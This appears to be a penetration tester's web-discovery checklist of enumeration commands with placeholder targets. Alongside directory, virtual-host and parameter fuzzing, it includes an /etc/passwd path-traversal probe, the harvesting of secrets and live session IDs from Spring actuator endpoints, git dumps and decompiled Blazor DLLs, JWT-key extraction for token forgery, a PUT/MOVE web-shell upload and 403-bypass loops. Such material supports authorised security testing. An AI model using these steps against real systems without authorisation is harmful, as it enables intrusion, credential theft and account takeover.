# Web discovery

## Fingerprint
whatweb -a 3 <Scheme>://<WebHost>
curl -skI <Scheme>://<WebHost>
A page that is not there, for the default error page and its version:
curl -sk <Scheme>://<WebHost>/nothing-8f3k.php | tail -5
- [ ] Server, language, framework and CMS versions noted, each one through searchsploit

## Directories and files
feroxbuster -u <Scheme>://<WebHost> -k -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -x php,txt,bak,old,zip -t 50 -o ferox.txt
Leftovers such as .git, .env and backups, quickly:
ffuf -c -u <Scheme>://<WebHost>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/quickhits.txt -ac
One folder at a time, with no recursion:
gobuster dir -k -u <Scheme>://<WebHost>/THE-FOLDER/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,bak -t 50
- [ ] Extensions matched to the stack: php, asp,aspx on IIS, jsp on Tomcat
- [ ] Thousands of hits of one size: stopped, and run again with -S THE-SIZE in feroxbuster or -fs THE-SIZE in ffuf
- [ ] Every new login: scanned again with -H 'Cookie: THE-COOKIE'
- [ ] The big list left running while I work: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
- [ ] 429 or errors from a small app: --rate-limit 50 in feroxbuster, -rate 50 in ffuf

## Spring Boot Actuator
The current SecLists Spring list includes the default and alternate actuator base paths:
ffuf -c -u <Scheme>://<WebHost>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/Programming-Language-Specific/Java-Spring-Boot.txt -ac
For each base path found, with the default /actuator shown here:
curl -sk <Scheme>://<WebHost>/actuator -o actuator.json
curl -sk <Scheme>://<WebHost>/actuator/sessions?username=<TargetUser> -o actuator-sessions.json
curl -sk <Scheme>://<WebHost>/actuator/env -o actuator-env.json
curl -sk <Scheme>://<WebHost>/actuator/mappings -o actuator-mappings.json
curl -sk <Scheme>://<WebHost>/actuator/beans -o actuator-beans.json
- [ ] Sessions need Spring Session and a username parameter: unexpired IDs and attribute names noted, then one read with /actuator/sessions/THE-SESSION-ID, never DELETE
- [ ] env gives property values and origins: passwords, tokens, keys, URLs and profiles saved; sanitized values can still leave useful names and locations
- [ ] mappings gives routes, methods, parameters and handler classes: every application route tried by hand with the methods and parameters shown
- [ ] beans gives types, resources and dependencies: application controllers, data sources and other internal components matched to routes and versions
- [ ] 401 or 403 retried with every login found; a separate management port scanned too, and an absent endpoint is not proof that another base path is closed

## Virtual hosts
The size of the default answer, to filter it out:
curl -sk <Scheme>://<WebHost> -H 'Host: nothing-8f3k.<Domain>' | wc -c
ffuf -c -u <Scheme>://<WebHost> -H 'Host: FUZZ.<Domain>' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -t 100 -fs THE-SIZE
- [ ] Each name found added with host add, at the pwn-broker prompt, then scanned for directories like the main site

## Parameters
Hidden names on a page that matters, by GET and by POST:
ffuf -c -u '<Scheme>://<WebHost>/THE-PAGE?FUZZ=1' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -ac
ffuf -c -u <Scheme>://<WebHost>/THE-PAGE -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'FUZZ=1' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -ac
A name that reads files:
ffuf -c -u '<Scheme>://<WebHost>/THE-PAGE?FUZZ=../../../../../../etc/passwd' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mr 'root:x:0:0'
arjun -u <Scheme>://<WebHost>/THE-PAGE
arjun -u <Scheme>://<WebHost>/THE-PAGE -m POST --headers 'Cookie: THE-COOKIE'
IDs in a parameter I already know:
ffuf -c -u '<Scheme>://<WebHost>/THE-PAGE?<Param>=FUZZ' -w <(seq 1 1000) -mc 200

## Crawl and read the source
katana -u <Scheme>://<WebHost> -d 3 -jc -kf robotstxt,sitemapxml -o katana.txt
grep '=' katana.txt | sort -u > params.txt
grep '\.js' katana.txt | grep -v '?' | sort -u > js.txt
curl -sk <Scheme>://<WebHost>/ | grep -oP '<!--.*?-->'
mkdir -p js && wget -q --no-check-certificate -P js -i js.txt
grep -hiE 'api[_-]?key|token|secret|passw|authorization' js/*
grep -hoE '/api/[a-zA-Z0-9/_-]+' js/* | sort -u
- [ ] robots.txt Disallow lines: the owner's own list of what matters
- [ ] Every route and key found tried by hand: hidden API routes often skip the checks the pages make
- [ ] A source map at the end of a minified file, such as app.js.map: the original code
API documentation left in place:
for p in swagger.json openapi.json api-docs swagger-ui.html graphql; do curl -sk -o /dev/null -w "%{http_code} /$p\n" "<Scheme>://<WebHost>/$p"; done

## Blazor WebAssembly assemblies
Browser developer tools first: application .dll files under _framework mean WebAssembly, not Blazor Server:
curl -sk <Scheme>://<WebHost>/_framework/blazor.boot.json -o blazor.boot.json
jq -r '.resources.assembly // {} | keys[]' blazor.boot.json | sort -u > blazor-dlls.txt
mkdir -p blazor-dlls
while read -r f; do curl -sk "<Scheme>://<WebHost>/_framework/$f" -o "blazor-dlls/$f"; done < blazor-dlls.txt
- [ ] The site's base path prepended when it is not /, and fingerprinted assembly names or a newer boot-manifest schema resolved from the actual JSON rather than an assumed key
- [ ] Framework DLLs separated from the application's own and third-party DLLs; every late-loading assembly captured while using each feature
ILSpy's GUI, or ilspycmd on Kali:
ilspycmd -o decompiled "blazor-dlls/THE-APPLICATION.dll"
grep -RniE 'symmetric|securitykey|jwt|issuer|audience|claim|password|secret|api/' decompiled
- [ ] Hardcoded symmetric JWT keys, claim names, issuer and audience, API routes, storage keys and client-side authorization logic recorded
- [ ] A key or role in the client is public and changeable: reproduce the exact token or request the server accepts, then work through :Pb api
- [ ] Client-side role checks are not server authorization; every discovered API route tested directly and through :Pb idor
- [ ] Blazor Server instead executes components on the server and uses SignalR for UI events; it does not ship the same application assemblies, so inspect _blazor traffic and API calls rather than inventing DLL downloads

## Backups and an exposed .git
A copy of a page the server hands out as text, source and passwords included:
for x in .bak .old .orig .save .txt '~'; do curl -sk -o /dev/null -w "%{http_code} %{url_effective}\n" "<Scheme>://<WebHost>/THE-PAGE$x"; done
for f in backup.zip www.zip site.tar.gz backup.sql; do curl -sk -o /dev/null -w "%{http_code} /$f\n" "<Scheme>://<WebHost>/$f"; done
curl -sk <Scheme>://<WebHost>/.git/HEAD
- [ ] ref: refs/heads/ back means the repository is exposed, even when /.git/ itself gives 403
git-dumper is in pwn-shop: tool install git-dumper, at the pwn-broker prompt.
git-dumper <Scheme>://<WebHost>/.git/ site-git
git -C site-git log --oneline
git -C site-git log -p | grep -iE 'passw|secret|token|key'

## Methods
echo 8f3k > test.txt
curl -sk -i -X OPTIONS <Scheme>://<WebHost>/THE-FOLDER/
curl -sk -T test.txt <Scheme>://<WebHost>/THE-FOLDER/
curl -sk <Scheme>://<WebHost>/THE-FOLDER/test.txt
davtest -url <Scheme>://<WebHost>/THE-FOLDER/
- [ ] PUT works and a script extension runs: a web shell, :Pb upload
- [ ] Only .txt allowed: uploaded as .txt, then renamed with MOVE, from cadaver

## A 403
The path once, as P, then every way round it:
P='THE-PAGE'
for p in "/$P" "/$P/" "/$P/." "//$P//" "/./$P/./" "/${P^^}" "/$P%20" "/$P%09" "/%2e/$P" "/$P..;/" "/$P;/" "/$P.json" "/$P?"; do curl -sk -o /dev/null -w "%{http_code} $p\n" "<Scheme>://<WebHost>$p"; done
for m in GET POST PUT PATCH OPTIONS TRACE; do curl -sk -o /dev/null -w "%{http_code} $m\n" -X $m "<Scheme>://<WebHost>/$P"; done
curl -sk -i "<Scheme>://<WebHost>/$P" -H 'X-Forwarded-For: 127.0.0.1'
curl -sk -i "<Scheme>://<WebHost>/$P" -H 'X-Real-IP: 127.0.0.1'
The proxy checks the real path while the app, often on IIS, routes by the header:
curl -sk -i <Scheme>://<WebHost>/ -H "X-Original-URL: /$P"
curl -sk -i <Scheme>://<WebHost>/ -H "X-Rewrite-URL: /$P"
- [ ] Still 403: tried again with every new login, and from inside after a pivot

## Next
- [ ] Each input found worked through: :Pb sqli, :Pb lfi, :Pb cmdi, :Pb upload, :Pb xss, :Pb login-forms
